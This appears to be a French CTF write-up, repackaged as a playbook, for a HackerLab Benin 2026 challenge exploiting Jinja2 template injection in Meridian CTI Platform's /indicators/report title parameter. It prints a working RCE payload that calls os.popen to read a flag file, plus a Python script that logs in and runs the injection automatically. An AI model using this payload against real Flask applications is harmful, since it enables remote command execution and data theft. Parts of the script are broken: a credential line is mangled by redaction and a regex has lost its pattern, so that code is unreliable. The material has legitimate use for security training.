# Death Match : Battle 01 · SSTI Jinja2 sur Meridian CTI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-919C21FE0E7BBDDE`
> Repository: DazBot13-boopt/hackerlab-benin-2026-wu
> Original path: web/hl-deathmatch-battle01.md
> Source: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/hl-deathmatch-battle01.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hackerlab Benin 2026 Wu
**Difficulty:** 

## Description

La plateforme Meridian CTI Platform v2.1.0 est vulnérable à une SSTI Jinja2 dans le paramètre title de /indicators/report. Le RCE permet de lire /flags/user.txt qui tourne toutes les ~10 minutes.

## Concept

La plateforme Meridian CTI Platform v2.1.0 est vulnérable à une SSTI Jinja2 dans le paramètre title de /indicators/report. Le RCE permet de lire /flags/user.txt qui tourne toutes les ~10 minutes.

## Objective

Reproduce the documented solution for Death Match : Battle 01 · SSTI Jinja2 sur Meridian CTI and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Topologie
- SSTI Jinja2
- Script de farm

## Tools

python

## Phases

### analysis: Topologie

Ports ouverts sur la cible : 22/ssh, 443/https, 8443/https-alt. Port 443 : Meridian CTI Platform v2.1.0, Flask/Gunicorn derrière nginx. Port 8443 : Internal API avec /api/docs exposé.

**Expected:** Attack  : {target_ip}
Defend  : {target_ip}
VPN     : interface hl_ad, routes {target_ip}/24 et {target_ip}/24

### analysis: SSTI Jinja2

La création de compte est ouverte. Après login, l'endpoint /indicators/report?title={{7*7}} retourne 49 : confirmation immédiate de la SSTI. Le payload RCE pour lire le flag : Le token hexadécimal retourné dans est la valeur brute du flag (sans le préfixe HLB2026{}).

**Expected:** {{request.application.__globals__.__builtins__.__import__('os').popen('cat /flags/user.txt').read()}}

### analysis: Script de farm

Les flags tournent toutes les ~10 minutes. Le script suivant lit et affiche automatiquement la valeur courante :

```python
#!/usr/bin/env python3
import html, re, urllib.parse, urllib.request, http.cookiejar

BASE = "https://{target_ip}"
USER, PASSWORD = <REDACTED_SECRET>", "A2026pass"

ctx = __import__("ssl")._create_unverified_context()
cookies = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(cookies),
    urllib.request.HTTPSHandler(context=ctx),
)

def post(path, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(BASE + path, data=body, method="POST")
    return opener.open(req, timeout=8).read()

post("/login", {"username": USER, "password": PASSWORD})
cmd = "cat /flags/user.txt"
payload = "{{request.application.__globals__.__builtins__.__import__('os').popen(" + repr(cmd) + ").read()}}"
query = urllib.parse.urlencode({"title": payload})
req = urllib.request.Request(BASE + "/indicators/report?" + query)
page = opener.open(req, timeout=8).read().decode("utf-8", "replace")
title = re.search(r"(.*?)", page, re.S)
token = <REDACTED_SECRET> if title else ""
if not re.fullmatch(r"[0-9a-f]{48}", token):
    raise SystemExit(f"unexpected token: <REDACTED_SECRET>")
print(f"<REDACTED_FLAG>}}")
```

## Source

- Repository: `DazBot13-boopt/hackerlab-benin-2026-wu`
- Path: `web/hl-deathmatch-battle01.md`
- Commit: `facce28709e521f4750037cadaaef9d6356eb723`
- URL: https://github.com/DazBot13-boopt/hackerlab-benin-2026-wu/blob/facce28709e521f4750037cadaaef9d6356eb723/web/hl-deathmatch-battle01.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
